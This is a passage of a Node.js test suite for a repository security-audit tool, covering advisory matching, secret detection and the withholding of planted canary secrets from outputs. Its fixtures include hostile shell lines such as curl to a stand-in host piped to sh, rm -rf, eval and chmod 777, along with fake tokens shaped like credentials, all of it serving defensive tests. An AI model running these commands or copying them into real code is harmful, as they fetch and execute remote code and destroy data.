  const lock = { name: 'app', packages: { '': { name: 'app' }, 'node_modules/jquery': { version: '3.4.0', resolved: 'https://registry.npmjs.org/jquery/-/jquery-3.4.0.tgz', dependencies: { a: '1' }, link: false } }, dependencies: { a: { version: '1.0.0', from: 'x', requires: { b: '1' }, dependencies: { b: { version: '1.0.0' } } } } };
  const manifest = { name: 'app', dependencies: { a: '^1.0.0' }, overrides: { a: { b: '1' } }, resolutions: { a: '1' }, pnpm: { overrides: { a: '1' }, x: { y: ['z'] } }, other: { a: ['b'] } };
  // a text for JSON.stringify would lose the depth of the stack, so the parser is given the value itself
  const parse = JSON.parse; const read = (file, v) => { JSON.parse = (t) => (t === 'odd' ? v : parse(t)); try { const r = m.collectComponents(new Map([[file, 'odd']])); m.decide(r.components, { against: r.against }); for (const c of r.components) { assert.equal(typeof c.name, 'string'); assert.equal(typeof c.version, 'string'); } } finally { JSON.parse = parse; } };
  for (const [file, v] of [['package-lock.json', lock], ['package.json', manifest]]) for (const o of oddCopies(v)) { n += 1; read(file, o); }
  const good = { id: 'GHSA-a', affected: [{ package: { ecosystem: 'npm', name: 'a' }, ranges: [{ type: 'SEMVER', events: [{ introduced: '0' }, { fixed: '2.0.0' }] }], versions: ['1.5.0'], database_specific: { last_known_affected_version_range: '<= 1.9.0' } }], database_specific: { severity: 'HIGH' } };
  for (const o of oddCopies(good)) { if (!o || typeof o !== 'object') continue; n += 1; const aff = m.affectedOf(o, 'npm', 'a'); String(m.rangeText(aff)); assert.ok(['high', 'unknown'].includes(m.severityOf(o))); for (const v of ['1.5.0', '^1.0.0', '']) assert.notEqual(m.inRange(aff, m.versionSet(v, 'npm')), 'no', JSON.stringify(v)); }
  for (const x of ODD()) { m.versionSet(x, 'npm'); assert.equal(m.parseVersion(typeof x === 'string' ? '' : x), null); }
  assert.ok(n > 1000);
  // the same through the whole audit, on both sides
  const server = await osv({ 'npm:jquery': [adv('GHSA-odd1', 'npm', 'jquery', [{ introduced: { toString: 1 } }]), adv('GHSA-odd2', 'npm', 'jquery', [{ introduced: '0' }], { affected: { versions: [{ toString: 1 }] } })] });
  const r = await audit(repo({ 'a/package-lock.json': JSON.stringify({ packages: { 'node_modules/jquery': { version: '3.4.0', resolved: 'https://registry.npmjs.org/jquery/-/jquery-3.4.0.tgz' } } }), 'b/package.json': '{"dependencies":{"b":{"toString":1}}}', 'c/package.json': `{"dependencies":{"c":${'['.repeat(20000)}${']'.repeat(20000)}}}`, 'd/package-lock.json': '{"packages":{"node_modules/d":{"version":{"toString":1}}}}' }), ['--advisory-url', server.url]);
  await server.close(); assert.equal(r.rc, 0, r.all); assert.equal(part(r, 'advisories').status, 'partial'); assert.deepEqual(r.json.findings.filter((f) => f.advisory === 'GHSA-odd1').map((f) => f.in_range), ['unknown']);
});

test('TEST-9507 the time to compare lines grows with the size of the file, not faster', async () => {
  const { lineKeys, loadAllowlist } = await import(path.join(ROOT, '.aai/scripts/lib/security-audit-core.mjs'));
  const list = RUNS.flatMap(([, u]) => [['', u, '', '!\n'], ['a', u], ['a', u, '', 'a\n']]);
  assert.deepEqual(grown((t) => lineKeys(t)(1), list), []);
  const allow = loadAllowlist('fingerprint ' + 'a'.repeat(40)); assert.deepEqual(grown((t) => allow.match({ file: 'a', text: t.replaceAll('\n', ' ') }), list), []);
});

// one line for each unit, each far longer than what the shared detector can read at once
test('TEST-9504 a package file beyond the size limit is named, not read, and holds its names back', async () => {
  const { collectComponents, decide } = await import(path.join(ROOT, '.aai/scripts/lib/security-advisories.mjs'));
  const read = (files, mentions = {}) => { const r = collectComponents(new Map(Object.entries(files)), new Map(Object.entries(mentions))); decide(r.components, { against: r.against }); return r; };
  const lock = JSON.stringify({ lockfileVersion: 3, packages: { 'node_modules/corp-a': { version: '1.0.0', resolved: 'https://registry.npmjs.org/corp-a/-/corp-a-1.0.0.tgz' } } }); const sent = (r) => r.components.filter((c) => c.held === null).map((c) => c.name);
  assert.deepEqual(sent(read({ 'x/package-lock.json': lock })), ['corp-a']);
  const big = `{"d":"${'x'.repeat(65530)} corp-a ${'a'.repeat(9 * 1024 * 1024)}"}`; // the name stands where two parts of the text meet
  for (const [files, mentions] of [[{ 'package.json': big }], [{ 'package-lock.json': big }], [{}, { 'yarn.lock': big }]]) {
    const r = read({ 'x/package-lock.json': lock, ...files }, mentions); assert.deepEqual(sent(r), []);
    for (const f of Object.keys(files)) { assert.ok(r.unread.includes(f)); assert.ok(r.gaps.some((g) => g.file === f && /too large, not read/.test(String(g.text)))); }
  }
  for (const f of ['a.html', 'requirements.txt', 'Dockerfile', 'compose.yml', '.github/workflows/a.yml']) { const r = read({ [f]: `<script a${' a'.repeat(4500000)}` }); assert.deepEqual(r.unread, [f]); assert.match(String(r.gaps[0].text), /too large, not read/); }
});

test('TEST-9501 a very long line is read in time, and to its end', async () => {
  const V = j('Zk4', 'qT9', 'wLm2', 'Xv7'); const long = 120000; const units = [' ', '\t', 'a', '_', 'a.', 'a b ', 'x="1" ', 'a: 1, ', '{"a":1},', '://', 'a://b:c ', j('AK', 'IA'), j('gh', 'p_'), 'secret ', 'password: ', `password=\\"a\\" `, 'token.', '\\', '"', "'", '=', ':', j('-----BEGIN ', 'PRIVATE KEY-----'), '-----BEGIN '];
  const lines = units.map((u) => `password ${u.repeat(Math.ceil(long / u.length))}`);
  const dir = repo({ 'one-line.txt': `${j('gh', 'p_a').repeat(1800000)} ${j('gh', 'p_', 'b7Rq3YtW5zVcM8nK1oS4uXdF6vI9hJ2eG0aP')}\n`, 'secrets.txt': `${lines.join('\n')}\n`, 'a.txt': `${lines.join('\n')}\nlast password="${V}"\n` });
  // a limit of CPU time for each process; what grows with the square of a line needs minutes for one of these
  const out = tmp('out'); const r = await new Promise((resolve) => { const p = spawn('bash', ['-c', 'ulimit -t 60; exec "$@"', 'bash', process.execPath, SCRIPT, '--offline', '--json', '--out', out], { cwd: dir, env }); let text = ''; p.stdout.on('data', (c) => { text += c; }); p.stderr.on('data', () => {}); p.on('close', (rc) => resolve({ rc, text })); });
  assert.equal(r.rc, 0, 'the detector did not finish within its CPU time'); const json = JSON.parse(r.text);
  assert.ok(json.findings.some((f) => f.file === 'a.txt' && f.line === units.length + 1), 'a line after them is read'); const c = part({ json }, 'secrets in files'); assert.equal(c.status, 'partial'); assert.equal(c.not_read, 1); assert.match(c.reason, /for their size: one-line\.txt;/, 'only that file is beyond the limit');
  assert.ok(json.findings.some((f) => f.file === 'one-line.txt' && f.rule === 'secret_token'), 'a line of 9 MB is read');
  assert.ok(!r.text.includes(V));
});

test('TEST-9501 a secret is found at every place of a long line, and no harmless long line is one', async () => {
  const V = j('Zk4', 'qT9', 'wLm2', 'Xv7'); const at = Array.from({ length: 60 }, (_, i) => 1500 + i * 67);
  const row = (n, mid, fill) => `${fill.repeat(Math.ceil(n / fill.length)).slice(0, n)}${mid}${fill.repeat(400)}`;
  const files = {
    'a.js': at.map((n) => row(n, ` password="${V}" `, 'a=1;')).join('\n'), 'b.js': at.map((n) => row(n, ` api_key: "${V}", `, '"n":"some words", ')).join('\n'), 'secrets.txt': at.map((n) => row(n, ` name: ${V} `, 'n: 1, ')).join('\n'),
    'url.env': at.map((n) => row(n, ` https://u:${V}@h.example `, 'n=1 ')).join('\n'), 'key.js': at.map((n) => row(n, `"${j('-----BEGIN ', 'PRIVATE KEY-----')}\\n${'Ab3dEf7h'.repeat(9)}"`, 'a=1;')).join('\n'),
    // tokens that only the detector knows, inside a run without a break, and a name that is longer than a piece
    'run.txt': at.map((n, i) => `${'a'.repeat(n)}${[`.${j('AS', 'IA', 'Q3EGZT7VLNRP5WYK')}.`, j('gh', 's_', 'b7Rq3YtW5zVcM8nK1oS4uXdF6vI9hJ2eG0aP')][i % 2]}${'/a.'.repeat(700)}`).join('\n'), 'secret-key.txt': at.map((n) => row(n, ` ${'a'.repeat(400)}_token_${'a'.repeat(400)}: "${V}" `, 'n: 1, ')).join('\n'),
    // words, references, addresses and names: nothing of it is a value
    'fine.js': at.map((n) => row(n, ' password="${TOKEN}" ', 'token: "some-words", secret="the-password", ')).join('\n'), 'secret-names.txt': at.map((n) => row(n, ' a: b ', 'first: word second: other-word url: https://a.example/b ')).join('\n'),
    // export at the start of a line only
    'secret.sh': at.map((n) => row(n, ' ', `echo export A=${V}; `)).join('\n'),
  };
  const r = await audit(repo(files)); const of = (f) => new Set(secrets(r).filter((x) => x.file === f).map((x) => x.line)).size;
  assert.deepEqual(Object.fromEntries(Object.keys(files).map((f) => [f, of(f)])), { 'a.js': 60, 'b.js': 60, 'secrets.txt': 60, 'url.env': 60, 'key.js': 60, 'run.txt': 60, 'secret-key.txt': 60, 'fine.js': 0, 'secret-names.txt': 0, 'secret.sh': 0 });
});

test('TEST-9501 the detector gets no long line, and every character of it', async () => {
  // awk itself, with a copy of what it is given
  const bin = tmp('bin'); const real = execFileSync('sh', ['-c', 'command -v awk'], { encoding: 'utf8' }).trim(); fs.writeFileSync(path.join(bin, 'awk'), `#!/bin/sh\ncat > "${bin}/in.$$"\nexec "${real}" "$@" < "${bin}/in.$$"\n`, { mode: 0o755 });
  const words = (n) => Array.from({ length: n }, (_, i) => `w${i}x`); const files = { 'a.txt': `token ${words(3000).join(' ')}\n`, 'b.txt': `token ${words(3000).join('')}\n`, 'c.txt': `token${' '.repeat(2000)}w1x${' '.repeat(900)}w2x\n`, 'd.txt': `token ${words(300).join('')}\n` };
  const out = tmp('out'); const r = spawnSync(process.execPath, [SCRIPT, '--offline', '--out', out], { cwd: repo(files), env: { ...env, PATH: `${bin}${path.delimiter}${env.PATH}` } }); assert.equal(r.status, 0);
  const given = fs.readdirSync(bin).filter((f) => f.startsWith('in.')).map((f) => fs.readFileSync(path.join(bin, f), 'latin1')).join('\n'); assert.ok(given.length > 10000);
  assert.ok(Math.max(...given.split('\n').map((l) => l.length)) <= 1025, 'the time grows with the square of a line'); assert.ok(!/[ \t]{17}/.test(given));
  const seen = new Set(given.match(/w\d+x/g)); assert.deepEqual(words(3000).filter((w) => !seen.has(w)), []);
});

test('TEST-9501 a file beyond the size limit is named as not read to its end', async () => {
  const token = j('gh', 'p_', 'b7Rq3YtW5zVcM8nK1oS4uXdF6vI9hJ2eG0aP'); const V = j('Zk4', 'qT9', 'wLm2', 'Xv7');
  const big = `${Array.from({ length: 200000 }, (_, i) => `the password ${i} is a word\n`).join('')}password="${V}"\n${token}\n`; const dir = repo({ 'big.txt': big, 'small.txt': `password="${V}"\n` });
  const check = (r, name, n) => { const p = part(r, name); assert.equal(p.status, 'partial', p.reason); assert.match(p.reason, /not read to the end, for their size: big\.txt/); assert.equal(p.not_read, 1); assert.match(r.json.verdict, /^INCOMPLETE/); assert.deepEqual([...new Set(secrets(r).map((f) => `${f.file} ${f.rule}`))].sort(), n); };
  check(await audit(dir), 'secrets in files', ['big.txt secret_token', 'small.txt credential_value']); // a token has a shape of its own and is found anywhere
  git(dir, 'rm', '-q', 'big.txt', 'small.txt'); git(dir, 'commit', '-q', '-m', 'gone'); const h = await audit(dir); assert.equal(part(h, 'secrets in files').status, 'complete'); check(h, 'secrets in history', ['big.txt secret_token', 'small.txt credential_value']);
});

function digest(dir) {
  const h = createHash('sha256');
  const walk = (d) => {
    for (const e of fs.readdirSync(d, { withFileTypes: true }).sort((a, b) => (a.name < b.name ? -1 : 1))) {
      const p = path.join(d, e.name);
      h.update(`${path.relative(dir, p)}\0`);
      if (e.isDirectory()) walk(p);
      else if (e.isSymbolicLink()) h.update(fs.readlinkSync(p));
      else { h.update(fs.readFileSync(p)); h.update(String(fs.statSync(p).mtimeMs)); }
    }
  };
  walk(dir);
  return h.digest('hex');
}

// An invented secret in every field of every file type the audit reads must not
// reach any output, state file or request, on good and on error paths.
const CANARY = {
  mixed: j('Xk29', 'fj3k', 'd9Qz', '71Lm'), aws: j('AK', 'IA', 'Q7ZP4MNB', '2XKD8WTR'), github: j('gh', 'p_', 'b7Rq3YtW5zVcM8nK1oS4uXdF6vI9hJ2eG0aP'),
  slack: j('xo', 'xb-', '6620194837', '-Wn5Bt2Yr8Lq'), hex: j('9f3c71', 'e04b8a', '62d5f1', '07ce94'), under: j('Tq4_', 'vN8x_', 'Zr2k', '7Wp3'),
  letters: j('QwEr', 'TyUi', 'OpAs'), digits: j('492911', '928374', '6655'), spelled: j('aG9sYS', '9tdW5k', '/x+Qz8='),
};
function canaryFiles(v) {
  const lock3 = (e) => JSON.stringify({ name: v, version: v, lockfileVersion: 3, packages: { '': { name: v }, ...e } });
  const NPM = 'https://registry.npmjs.org/';
  return {
    '.github/workflows/a.yml': `name: ${v}\nenv: { K: ${v} }\nsteps:\n  - uses: actions/checkout@${v}\n  - uses: ${v}/x@v1\n  - uses: x/${v}@v1\n  - uses: ${v}\n  - uses: actions/cache@${'c'.repeat(40)} # ${v}\n  - uses: docker://bot:${v}@reg.example/${v}:1\n  - uses: docker://nginx:${v}\n  - { uses: "a/b@${v}" }\n`,
    'x/action.yml': `runs:\n  steps:\n    - uses: ${v}@${v}\n`,
    'l3/package-lock.json': lock3({ [`node_modules/${v}`]: { version: '1.0.0', resolved: `${NPM}${v}/-/${v}-1.0.0.tgz` }, 'node_modules/okay': { version: v, resolved: `${NPM}okay/-/okay-${v}.tgz` }, 'node_modules/other': { version: `1.0.0-${v}`, resolved: `https://bot:${v}@npm.example/${v}.tgz` }, 'node_modules/named': { name: v, version: '1.0.0' }, 'node_modules/linked': { link: true, resolved: v } }),
    'l1/package-lock.json': JSON.stringify({ lockfileVersion: 1, dependencies: { [v]: { version: '1.0.0' }, gitdep: { version: `git+https://bot:${v}@git.example/x.git#${v}` }, nest: { version: v, dependencies: { [`@${v}/x`]: { version: v } } } } }),
    'p/package.json': JSON.stringify({ name: v, dependencies: { [v]: '1.0.0', dep: v, url: `https://bot:${v}@h.example/x.tgz`, alias: `npm:${v}@1` }, devDependencies: { [`@s/${v}`]: `^${v}` }, optionalDependencies: { opt: `>=1.0.0 ${v}` } }),
    'q/package.json': JSON.stringify({ dependencies: { [v]: '1.0.0' } }), 'q/package-lock.json': lock3({}),
    'broken/package.json': `{ "dependencies": { "${v}": ${v}`, 'broken/package-lock.json': `${v}`,
    'requirements.txt': `${v}\n${v}==1.0\nDB_PASSWORD=${v}\nflask==${v}\nflask[${v}]==1.0\nflask==1.0 ; ${v}\nflask @ https://bot:${v}@h.example/${v}.whl\n-i https://bot:${v}@h.example/simple\n-r ${v}.txt\n-e ./${v}\n./${v}/x.whl\nflask==1.0 --hash=sha256:${v}\n${v} ${v}\npassword: ${v}\n`,
    'secrets/requirements.txt': `API_TOKEN=${v}\nflask==1.0 # password = ${v}\n`,
    Dockerfile: `FROM bot:${v}@reg.example/x:1\nFROM https://bob:${v}@reg.example/x:1\nFROM reg.example/${v}:1\nFROM nginx:${v}\nFROM nginx:1.19-${v}\nFROM caddy:${v}\nFROM \${R:-${v}}\nFROM a/b@sha256:${v}\nFROM scratch AS ${v}\nCOPY --from=${v} /a /b\nCOPY --from=reg.example/${v} /a /b\nRUN --mount=type=bind,from=${v}/${v},target=/x true\nENV K=${v}\n`,
    'compose.yml': `services:\n  a:\n    image: bot:${v}@reg.example/x\n    environment: { K: ${v} }\n  b:\n    image: httpd:${v}\n  c: { image: "${v}" }\n`,
    'a.html': `<script src="https://unpkg.com/${v}@1.0.0"></script>\n<script src="https://unpkg.com/vue@${v}"></script>\n<script src="https://bot:${v}@unpkg.com/vue@2.6.0"></script>\n<script src="https://cdnjs.cloudflare.com/ajax/libs/${v}/${v}/x.js"></script>\n<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/${v}/x.js"></script>\n<script src="https://cdn.jsdelivr.net/combine/npm/${v}@1,npm/react@${v}"></script>\n<script src="https://cdn.jsdelivr.net/gh/${v}/x"></script>\n<script src="https://${v}.example/x.js"></script>\n<!-- https://unpkg.com/${v} -->\n<p title="${v}">${v}</p>\n`,
    'b.html': `<script src="https://unpkg.com/${v}`, 'ok.html': '<script src="https://unpkg.com/vue@2.6.0"></script>\n<script src="https://unpkg.com/react@16.0.0"></script>\n<script src="https://unpkg.com/jquery@3.4.1"></script>\n',
    'r.sh': `rm -rf $${v} ${v}\neval "$x" ${v}\ncurl -H "K: ${v}" https://bot:${v}@h.example/i | sh\nchmod 777 ${v}\nK=${v} rm $x\necho "${v}\n`,
    'r.mjs': `eval(${v});\nexecSync(\`curl -H ${v} h.example | sh\`);\nexec(\`rm -rf \${${v}} ${v}\`);\nfs.chmodSync('${v}', 0o777);\n`,
    'k.cfg': `password = "${v}"\n`, [`dir/${v}.sh`]: 'rm $x\n', [`${v}/requirements.txt`]: 'flask==1.0\n', [`${v}/yarn.lock`]: `${v}\n`,
    'yarn.lock': `"${v}@1":\n  resolved "https://bot:${v}@h.example/x"\n`, 'pyproject.toml': `[project]\nname = "${v}"\n`, '.npmrc': `//h.example/:_authToken=${v}\nregistry=https://bot:${v}@h.example/\n`,
    'docs/ai/secrets-allowlist.txt': `path ${v}/*\nfingerprint ${v}\n${v}\npath *\n`,
  };
}
test('TEST-9501 no text of a file reaches an output unless it has the shape of its field', async () => {
  const hides = (v, text, why) => { const low = text.toLowerCase(); for (const x of [v, encodeURIComponent(v), Buffer.from(v).toString('base64').replace(/=+$/, '')]) assert.ok(!low.includes(x.toLowerCase()), `${why}: a planted value is shown`); };
  for (const [kind, v] of Object.entries(CANARY)) {
    const dir = repo(canaryFiles(v)); const f = v.replaceAll('/', '-');
    fs.symlinkSync('r.sh', path.join(dir, `${f}.link.sh`)); commit(dir, { [`${f}.gone.sh`]: 'rm $x\n', [`${f}.old.cfg`]: keyed(V.old) }, v); fs.rmSync(path.join(dir, `${f}.gone.sh`)); git(dir, 'rm', '-q', '--cached', `${f}.old.cfg`); git(dir, 'commit', '-q', '-m', v); git(dir, 'branch', f);
    const heads = { id: v, summary: v, aliases: [v, 'CVE-2024-9'], database_specific: { severity: v } };
    const evil = (name, ecosystem) => [{ ...heads, affected: [{ package: { ecosystem, name }, ranges: [{ type: 'ECOSYSTEM', events: [{ introduced: v }, { fixed: v }] }], versions: [v] }] }, adv('GHSA-ok-1', ecosystem, name, [{ introduced: '0' }, { fixed: `9.0.0-${v}` }])];
    const s = await osv(Object.fromEntries([['npm', 'vue'], ['npm', 'react'], ['npm', 'jquery'], ['npm', 'okay'], ['PyPI', 'flask'], ['Bitnami', 'nginx'], ['Bitnami', 'apache'], ['GitHub Actions', 'actions/checkout']].map(([e, n]) => [`${e}:${n}`, evil(n, e)])));
    const A = ['--advisory-url', s.url, '--public', 'flask,dep,opt'];
    const r = await audit(dir, [...A, '--json']);
    assert.equal(r.rc, 0, r.stderr); assert.ok(s.seen.length >= 7, 'the lookup ran');
    hides(v, r.all + r.md + r.text + r.list, kind); hides(v, JSON.stringify(s.seen), `${kind}, request`);
    assert.match(r.text, /withheld/); assert.equal(part(r, 'advisories').status, 'partial');
    assert.ok(r.json.notes.some((n) => /requirements\.txt:1\b/.test(n)), 'what is withheld has its file and line');
    // offline, a failed source, a file that cannot be read, a tampered state, and every step
    const more = [await audit(dir, ['--offline'])];
    const bad = await osv(Object.fromEntries(['npm:vue', 'PyPI:flask'].map((k) => [k, (res) => { res.statusCode = 500; res.end(v); }]))); more.push(await audit(dir, ['--advisory-url', bad.url, '--public', 'flask'])); await bad.close();
    for (const x of more) hides(v, x.all + x.md + x.text + x.list, `${kind}, second run`);
    const vf = path.join(tmp('v'), 'v.json'); const ids = r.json.findings.filter((f) => f.class !== 'secret').map((f) => f.id);
    fs.writeFileSync(vf, JSON.stringify(Object.fromEntries(ids.map((id) => [id, { status: 'confirmed', reason: `read ${v}` }]))));
    const state = path.join(dir, 'docs/ai/security-audit'); const B = path.join(state, 'batch.json'); const L = path.join(state, 'ledger.jsonl');
    const go = async (...a) => { const q = await run(dir, a); hides(v, q.all, `${kind}, ${a[0]}`); for (const f of [B, L]) if (fs.existsSync(f)) hides(v, fs.readFileSync(f, 'utf8'), `${kind}, ${a[0]}, state`); return q; };
    const prop = await go('--propose', ids.join(','), ...A, '--verdicts', vf); assert.equal(prop.rc, 0); assert.match(prop.all, /its path is withheld/);
    assert.equal((await go('--approve', '--by', 'owner')).rc, 0);
    const one = JSON.parse(fs.readFileSync(B, 'utf8')).items.find((i) => i.file === 'r.sh').id;
    put(dir, { 't.sh': `echo ${v}; echo ${v} >&2; exit 1\n` });
    assert.ok([2, 3].includes((await go('--red', one, '--test', `sh t.sh ${v}`, '--test-file', 't.sh')).rc), 'a command with the shape of a secret is not recorded');
    assert.equal((await go('--red', one, '--test', 'sh t.sh', '--test-file', 't.sh')).rc, 0);
    await go('--green', one);
    assert.equal((await go('--verify', '--reverted', '--sweep-cmd', `sh t.sh`)).rc, 5, 'the output of the sweep is not passed on');
    await go('--status');
    const tamper = async (f, body, ...a) => { fs.writeFileSync(f, body); const q = await run(dir, a); hides(v, q.all, `${kind}, tampered`); };
    await tamper(L, `${JSON.stringify({ batch_id: v, at: v, status: v, id: v, sweep: { rc: v } })}\n`, '--status');
    await tamper(L, `{ "${v}`, '--status'); fs.rmSync(B); fs.rmSync(L);
    await tamper(B, JSON.stringify({ batch_id: v, items: [{ id: v, file: v }], approved: true }), '--green', v);
    for (const item of [{ id: v, file: 'r.sh' }, { id: one, file: '../a:b' }]) { put(dir, { 'docs/ai/security-audit/batch.json': JSON.stringify({ batch_id: 'b', items: [item] }) }); const q = await run(dir, ['--approve', '--by', 'owner']); hides(v, q.all, `${kind}, tampered item`); assert.equal(q.rc, 3); assert.match(q.all, /cannot be read/); }
    await tamper(B, JSON.stringify({ batch_id: v, items: [{ id: one, file: 'r.sh', rule: v, evidence: v, package: v, reason: v, lines: [v] }], refused: [{ id: v, reason: v }], scan: { url: v, privateNames: [v] } }), '--approve', '--by', 'owner');
    hides(v, fs.readFileSync(B, 'utf8'), `${kind}, a tampered batch written again`); assert.match(fs.readFileSync(B, 'utf8'), /"approved": true/);
    await tamper(vf, `{ ${v}`, '--offline', '--out', tmp('o'), '--verdicts', vf);
    await tamper(vf, JSON.stringify({ [v]: { status: v, reason: v } }), '--offline', '--out', tmp('o'), '--verdicts', vf);
    fs.chmodSync(path.join(dir, 'r.sh'), 0o000);
    const dark = await run(dir, ['--offline', '--out', tmp('o')]); hides(v, dark.all, `${kind}, unreadable file`); assert.equal(dark.rc, 4);
    fs.chmodSync(path.join(dir, 'r.sh'), 0o644);
    await s.close();
  }
  // plain fields are shown: the shapes do not withhold ordinary names, versions, images and paths
  const names = ['lodash', 'left-pad', 'socket.io', 'i18next', 'base64-js', 'd3', 'web3', 'JSONStream', 'uuid', 'es5-ext', 'h3', 'sha256-es', 'core-js-pure'];
  const vers = ['1.0.0', '^1.2.3', '~0.4', '>=1.0.0 <2.0.0', '1.x', '*', 'latest', '2.0.0-rc.1', '^1.0.0 || ^2.0.0', '3.0.0-beta.12', '1.2.3 - 2.3.4', '5.0.0-alpha.20240101', '0.1'];
  const plain = await audit(repo({ 'web app/package.json': JSON.stringify({ dependencies: Object.fromEntries(names.map((n, i) => [n, vers[i]])) }), 'src/a+b (copy)/requirements.txt': 'zope.interface==5.4.0\nSQLAlchemy~=1.4\nruamel.yaml>=0.17,<0.18\nh5py==3.1.0.post1\nPy_YAML==6.0rc1\n', 'log-20261224T111300Z/Dockerfile': 'FROM reg.example:5000/team/app-base:1.2-alpine3.18\nFROM python:3.12-slim-bookworm\nFROM reg.example/team/tool:1@sha256:' + 'a'.repeat(64) + '\n' }));
  assert.ok(!/withheld/.test(JSON.stringify({ ...plain.json, limits: [] })), plain.json.notes.join('\n'));
  for (const x of [...names, 'zope-interface', 'web app/package.json', 'reg.example:5000/team/app-base:1.2-alpine3.18', 'python:3.12-slim-bookworm', 'log-20261224T111300Z/Dockerfile']) assert.ok(plain.text.includes(x), x);
  assert.ok(plain.json.notes.some((n) => n.endsWith('image reg.example/team/tool:1')), 'a digest is dropped, the image is named');
  const login = await audit(repo({ Dockerfile: 'FROM bob:hunter@reg.example/team/tool:1\n' }));
  assert.ok(!/hunter/.test(login.text + login.md + login.all)); assert.ok(login.json.notes.some((n) => /^Dockerfile:1: .*withheld/.test(n)), 'an image with a password is withheld whole, with its line');
  // a message shows a value only when it went through a shape
  const o = await import(path.join(ROOT, '.aai/scripts/lib/security-output.mjs'));
  assert.equal(String(o.T`a ${'raw'} b ${2} c ${o.S.path('x.sh')} d ${undefined} e ${{ toString: () => 'raw' }}`), 'a (withheld) b 2 c x.sh d (withheld) e (withheld)');
  assert.throws(() => o.sayJson({ stamp: 'raw' }), TypeError); assert.throws(() => o.ask('http://127.0.0.1:1', 'npm', 'a b'), /not sent/);
  // one module writes; the others have no way out
  const src = (f) => fs.readFileSync(path.join(ROOT, '.aai/scripts', f), 'utf8');
  for (const f of ['security-audit.mjs', 'lib/security-audit-core.mjs', 'lib/security-advisories.mjs', 'lib/security-audit-runner.mjs', 'lib/security-audit-part.mjs']) assert.ok(!/console\.|process\.std(?:out|err)|writeFile|appendFile|createWriteStream|atomicWrite|\bfetch\(|'inherit'/.test(src(f)), `${f} writes on its own`);
});

test('TEST-9506 the audit writes only its report and sends only package names', async () => {
  const outside = path.join(tmp('outside'), 'o.cfg');
  fs.writeFileSync(outside, keyed(V.old));
  const dir = repo({
    ...STACK,
    'web/.npmrc': '@hidden:registry=https://npm.corp.example/\n',
    'lib/.npmrc': '@hidden:registry=https://npm.corp.example/\n',
    'lib/package.json': JSON.stringify({ dependencies: { '@hidden/core': '1.0.0', '@acme/widget': '1.0.0', 'left-out': '1.0.0', react: '16.0.0', forked: `git+https://bot:${V.old}@git.corp.example/x.git` } }),
    'v1/package-lock.json': JSON.stringify({ lockfileVersion: 1, dependencies: { gitdep: { version: `git+https://bot:${V.old}@git.corp.example/y.git#abc` } } }),
    'img/Dockerfile': `FROM \${REG:-bot:${V.old}@reg.example/x}\n`,
    'svc/requirements.txt': '--extra-index-url https://pypi.corp.example/simple\ncorp-internal==1.0\n',
    'ci.cfg': keyed(V.keyed),
    '.github/workflows/own.yml': 'steps:\n  - uses: Fixture-Owner/private-action@v1\n',
  });
  git(dir, 'remote', 'add', 'origin', 'https://github.com/fixture-owner/app.git');
  fs.symlinkSync(outside, path.join(dir, 'link.cfg'));
  git(dir, 'add', '-A'); git(dir, 'commit', '-q', '-m', 'link');
  fs.appendFileSync(path.join(dir, 'ci.cfg'), 'dirty\n');
  const s = await osv(ANSWERS);
  const before = digest(dir);
  const r = await audit(dir, ['--advisory-url', s.url, '--private', '@acme,left-out']);
  await s.close();
  assert.equal(r.rc, 0, r.all);
  assert.equal(digest(dir), before, 'work tree and git directory unchanged');
  assert.ok(!secrets(r).some((f) => f.file === 'link.cfg'), 'a symbolic link is not followed');
  assert.ok(s.seen.length > 5);
  for (const q of s.seen) {
    assert.equal(q.method, 'POST'); assert.equal(q.url, '/v1/query');
    const b = JSON.parse(q.body);
    assert.deepEqual(Object.keys(b).filter((k) => k !== 'page_token'), ['package']);
    assert.deepEqual(Object.keys(b.package).sort(), ['ecosystem', 'name']);
  }
  const sent = JSON.stringify(s.seen);
  assert.ok(!(r.text + r.md + r.all).includes(V.old), 'credentials in a dependency URL are not shown');
  for (const name of ['@corp/inner', '@hidden/core', '@acme/widget', 'left-out', 'forked', 'gitdep', 'corp-internal', 'rivate-action', 'secret-app-name', 'linked', V.keyed, 'ixture-owner', 'test@example.com', path.basename(dir)]) {
    assert.ok(!sent.includes(name), `${name} was sent`);
  }
  for (const name of ['@corp/inner', '@hidden/core', '@acme/widget', 'left-out', 'forked', 'corp-internal', 'rivate-action']) {
    assert.ok(r.json.notes.join('\n').includes(name), `${name} is named as not looked up`);
  }
  assert.equal(part(r, 'advisories').status, 'partial');
  // names that are private by another spelling, by the workspace, by an ignored .npmrc or by the remote
  const hold = async (files, args = [], prepare = () => {}) => {
    const d = repo(files); prepare(d);
    const o = await osv({}); const x = await audit(d, ['--advisory-url', o.url, ...args]); await o.close();
    return { sent: o.seen.map((q) => JSON.parse(q.body).package.name), notes: x.json.notes.join('\n'), status: part(x, 'advisories').status, reason: part(x, 'advisories').reason };
  };
  // a lock file with one entry per name
  const LOCKED = (e) => JSON.stringify({ lockfileVersion: 3, packages: Object.fromEntries(Object.entries(e).map(([n, x]) => [`node_modules/${n}`, { version: '1.0.0', ...x }])) });
  const PUB = (n, host = 'registry.npmjs.org') => ({ resolved: `https://${host}/${n}/-/${n.split('/').pop()}-1.0.0.tgz` });
  const uses = (n) => ({ '.github/workflows/c.yml': `steps:\n  - uses: ${n}@v1\n` });
  const spelled = await hold({ 'requirements.txt': 'Corp_Internal==1.0\n', 'package.json': JSON.stringify({ dependencies: { '@acme/w': '1.0.0' } }), ...uses('Acme/Tool') }, ['--private', 'Corp_Internal', '--private', 'acme/tool,@Acme/*']);
  assert.deepEqual(spelled.sent, [], 'every --private counts, in any spelling'); assert.equal(spelled.status, 'partial');
  const typo = await hold({ 'package.json': JSON.stringify({ dependencies: { '@acme/w': '1.0.0', other: '1.0.0' } }) }, ['--private', '@acne']);
  assert.deepEqual(typo.sent, [], 'nothing is sent while a --private entry matches no name'); assert.equal(typo.status, 'failed'); assert.match(typo.reason, /@acne/);
  assert.deepEqual((await hold({ 'package.json': JSON.stringify({ dependencies: { '@acme/w': '1.0.0' } }) }, ['--private', 'acme'])).sent, [], 'a scope without its @');
  assert.equal((await run(dir, ['--offline', '--out', 'a', '--out', 'b'])).rc, 2, 'another option given twice is a usage error');
  const ws = await hold({
    'package-lock.json': JSON.stringify({ lockfileVersion: 3, packages: { '': {}, 'node_modules/@corp/core': { resolved: 'packages/core', link: true }, 'packages/core': { name: '@corp/core', version: '1.0.0' } } }),
